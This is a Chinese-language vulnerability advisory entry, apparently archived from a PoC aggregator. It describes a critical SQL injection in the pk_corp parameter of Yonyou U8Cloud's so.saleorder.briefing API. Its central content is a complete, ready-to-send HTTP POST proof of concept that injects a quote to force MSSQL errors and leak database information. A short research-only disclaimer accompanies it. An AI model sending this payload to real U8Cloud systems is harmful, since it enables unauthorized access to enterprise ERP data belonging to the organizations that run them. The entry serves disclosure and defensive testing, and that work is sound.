---
title: 用友U8Cloud /u8cloud/openapi/so.saleorder.briefing SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 用友
product: 用友U8Cloud
published: '2026-04-24'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/S-w7v5TJIRL7X5iFDKGvHoszIAyu-KxtqTu4XgDI4fNt3Fo_TYUksFw-R2JZW02VzU6TYV-vE4qPiu3jV7t16pLRaFHwXzRfjdGXrqMNT9LuOSuQOJk8JdJye9I
references:
- https://www.ufida168.com/case_detail/3200.html
- https://cn-sec.com/archives/3953631.html
- https://cn-sec.com/archives/tag/u8cloud/page/3
---

# 用友U8Cloud /u8cloud/openapi/so.saleorder.briefing SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S-w7v5TJIRL7X5iFDKGvHoszIAyu-KxtqTu4XgDI4fNt3Fo_TYUksFw-R2JZW02VzU6TYV-vE4qPiu3jV7t16pLRaFHwXzRfjdGXrqMNT9LuOSuQOJk8JdJye9I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：用友U8Cloud
- **收录日期**：2026-04-24
- **PoC 状态**：Public

## 描述

用友U8Cloud是用友公司面向中大型企业提供的云端ERP管理系统，涵盖财务管理、供应链管理、生产制造、人力资源等多个业务模块。该系统采用B/S架构，支持多组织、多账簿、多币种等复杂业务场景。用友U8Cloud的 /u8cloud/openapi/so.saleorder.briefing 接口存在SQL注入漏洞，攻击者可通过pk_corp参数构造恶意SQL语句，利用MSSQL数据库特性触发数据库错误，获取数据库敏感信息。

## PoC

```http
POST /u8cloud/openapi/so.saleorder.briefing?appcode=huo&isEncrypt=N HTTP/1.1
Host: 
Content-Type: application/json;charset=UTF-8
Content-Length: 105
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Cache-Control: max-age=0

{"pk_corp":"00010000000000043041'","cuserid":"user123","date_begin":"2025-04-10","date_end":"2025-04-10"}
```

独立文件：[`pocs/2026/2026_用友u8cloud-u8cloud-openapi-so-saleorder-briefing-sql-注入漏洞.http`](../../pocs/2026/2026_用友u8cloud-u8cloud-openapi-so-saleorder-briefing-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.ufida168.com/case_detail/3200.html
- https://cn-sec.com/archives/3953631.html
- https://cn-sec.com/archives/tag/u8cloud/page/3
